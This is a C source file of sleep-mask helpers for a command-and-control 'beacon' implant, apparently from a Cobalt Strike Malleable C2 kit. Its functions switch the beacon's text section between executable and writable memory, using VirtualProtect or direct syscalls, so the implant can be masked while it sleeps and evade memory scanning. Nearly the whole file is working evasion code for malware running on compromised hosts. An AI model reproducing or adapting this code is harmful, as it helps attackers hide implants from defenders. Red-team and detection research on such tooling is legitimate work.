/*
    Helper functions to help mask the text section when beacon sleeps.
    The masking of the text section is based on the Malleable C2 profile
    setting stage.userwx.

    stage.userwx = true
       Beacon will mask the text section when it sleeps as the memory
       protection is set to RWX.

    stage.userwx = false
       Beacon will not mask the section as the memory protection is set
       to RX in this case.

       These functions will help with that, so beacon can modify the
       memory protection before sleeping to RW to mask the section and
       when it wakes back up will un-mask the section and set the
       protection back to RX.
*/

int initialized = 0;

BOOL drip_protect_section(LPVOID baseAddress, SIZE_T size, DWORD protect, DWORD pageSize, PDWORD previous) {
    DWORD bytesProtected = 0;

    LPVOID lpCurrent = baseAddress;
    while (bytesProtected < size) {
        DWORD bytesToProtect = (size - bytesProtected < pageSize) ? (size - bytesProtected) : pageSize;
        
#if USE_SYSCALLS
        SIZE_T regionSize = bytesToProtect;
        PVOID ptr = lpCurrent;
        
        if (0 != NtProtectVirtualMemory(GetCurrentProcess(), (PVOID) &ptr, &regionSize, protect, previous)) {
            DLOG("Failed to change protection on drip-loaded page, crash is likely.\n");
            return FALSE;
        }
#else
        if (!VirtualProtect(lpCurrent, bytesToProtect, protect, previous)) {
            DLOG("Failed to change protection on drip-loaded page, crash is likely.\n");
            return FALSE;
        }
#endif
        
        bytesProtected += bytesToProtect;
        lpCurrent = (LPVOID)((ULONG_PTR)lpCurrent + bytesToProtect);
    }

    return TRUE;
}

PALLOCATED_MEMORY_SECTION get_text_section(PBEACON_INFO beacon_info) {
   int regionIndex = 0, sectionIndex = 0;
   PALLOCATED_MEMORY_SECTION pSection = NULL;

   for (regionIndex = 0; regionIndex < sizeof(beacon_info->allocatedMemory.AllocatedMemoryRegions) / sizeof(ALLOCATED_MEMORY_REGION); ++regionIndex) {
      /* only look for the beacon memory region */
      if (beacon_info->allocatedMemory.AllocatedMemoryRegions[regionIndex].Purpose == PURPOSE_BEACON_MEMORY) {
         for (sectionIndex = 0; sectionIndex < sizeof(beacon_info->allocatedMemory.AllocatedMemoryRegions[regionIndex].Sections) / sizeof(ALLOCATED_MEMORY_SECTION); ++sectionIndex) {
            /* Set a pointer to the section */
            pSection = &beacon_info->allocatedMemory.AllocatedMemoryRegions[regionIndex].Sections[sectionIndex];
            if (pSection->Label == LABEL_TEXT) {
               return pSection;
            }
         }
      }
   }

   return NULL;
}

void setup_text_section(PBEACON_INFO beacon_info) {
   PALLOCATED_MEMORY_SECTION pTextSection = NULL;

   // Only initialize once
   if (initialized) {
		return;
   }
   initialized = 1;

   pTextSection = get_text_section(beacon_info);

	/* Check if the text section can be masked */
   if (pTextSection == NULL || pTextSection->BaseAddress == NULL || pTextSection->MaskSection == FALSE) {
      return;
   }

	/* Check to see if VirtualProtect will be needed. */
   if (pTextSection->CurrentProtect == PAGE_EXECUTE_READWRITE) {
      return;
   }

#if USE_SYSCALLS
	// Using a system call for VirtualProtect, additional setup required.
	#ifdef SYSCALLS_beacon
		if (!initializeSyscalls())
	#else
		if (!SW3_PopulateSyscallList())
	#endif
		{
			DLOGT("Failed to initialize syscalls, text section will not be masked");
			pTextSection->MaskSection = FALSE;
			return;
		}
#else
	// Using standard Windows API, no additional setup required.
#endif

}

void mask_text_section(PBEACON_INFO beacon_info) {
   PALLOCATED_MEMORY_SECTION pTextSection = get_text_section(beacon_info);

   if (pTextSection == NULL || pTextSection->BaseAddress == NULL || pTextSection->MaskSection == FALSE) {
      return;
   }

   /* Change protection if needed */
   DLOG("sleep_mask: mask_text_section protections %x %x\n", pTextSection->CurrentProtect, pTextSection->PreviousProtect);
   if (pTextSection->CurrentProtect == PAGE_EXECUTE_READ) {
      DWORD old;
      /* if we were drip loaded, we have to change protection in chunks*/
      if(pTextSection->DripLoadPageSize) {
         if(!drip_protect_section(pTextSection->BaseAddress, pTextSection->VirtualSize, PAGE_READWRITE, pTextSection->DripLoadPageSize, &old)) {
            DLOGT("Failed to drip-protect the text section, it will not be masked\n");
            return;
         }
      }
      else {
#if USE_SYSCALLS
		   SIZE_T size = pTextSection->VirtualSize;
		   PVOID ptr = pTextSection->BaseAddress;

		   if (0 != NtProtectVirtualMemory(GetCurrentProcess(), (PVOID) &ptr, &size, PAGE_READWRITE, &old)) {
			   DLOGT("Failed to protect virtual memory, text section will not be masked");
			   return;
		   }
#else
         if (!VirtualProtect(pTextSection->BaseAddress, pTextSection->VirtualSize, PAGE_READWRITE, &old)) {
            DLOGT("Failed to protect virtual memory, text section will not be masked\n");
            return;
         }
#endif
      }

      pTextSection->CurrentProtect = PAGE_READWRITE;
      pTextSection->PreviousProtect = old;
      DLOG("sleep_mask: mask_text_section updated protections %x %x\n", pTextSection->CurrentProtect, pTextSection->PreviousProtect);
   }

   /* Mask the text section */
   mask_section(beacon_info, pTextSection);
}

void unmask_text_section(PBEACON_INFO beacon_info) {
   PALLOCATED_MEMORY_SECTION pTextSection = get_text_section(beacon_info);

   if (pTextSection == NULL || pTextSection->BaseAddress == NULL || pTextSection->MaskSection == FALSE) {
      return;
   }

   /* Unmask the text section */
   mask_section(beacon_info, pTextSection);

   /* Change protection back if needed */
   DLOG("sleep_mask: unmask_text_section protections %x %x\n", pTextSection->CurrentProtect, pTextSection->PreviousProtect);
   if (pTextSection->CurrentProtect == PAGE_READWRITE) {
      DWORD old;
      if(pTextSection->DripLoadPageSize) {
         if(!drip_protect_section(pTextSection->BaseAddress, pTextSection->VirtualSize, pTextSection->PreviousProtect, pTextSection->DripLoadPageSize, &old)) {
            DLOGT("Failed to drip-protect the text section back to executable\n");
            return;
         }
      }
      else {
#if USE_SYSCALLS
		   SIZE_T size = pTextSection->VirtualSize;
		   PVOID ptr = pTextSection->BaseAddress;
		   if (0 != NtProtectVirtualMemory(GetCurrentProcess(), (PVOID) &ptr, &size, pTextSection->PreviousProtect, &old)) {
            DLOGT("Failed to protect virtual memory, text section is not executable\n");
            return;
		   }
#else
         if (!VirtualProtect(pTextSection->BaseAddress, pTextSection->VirtualSize, pTextSection->PreviousProtect, &old)) {
            DLOGT("Failed to protect virtual memory, text section is not executable\n");
            return;
         }
#endif
      }

      pTextSection->CurrentProtect = pTextSection->PreviousProtect;
      pTextSection->PreviousProtect = old;
      DLOG("sleep_mask: unmask_text_section updated protections %x %x\n", pTextSection->CurrentProtect, pTextSection->PreviousProtect);
   }
}
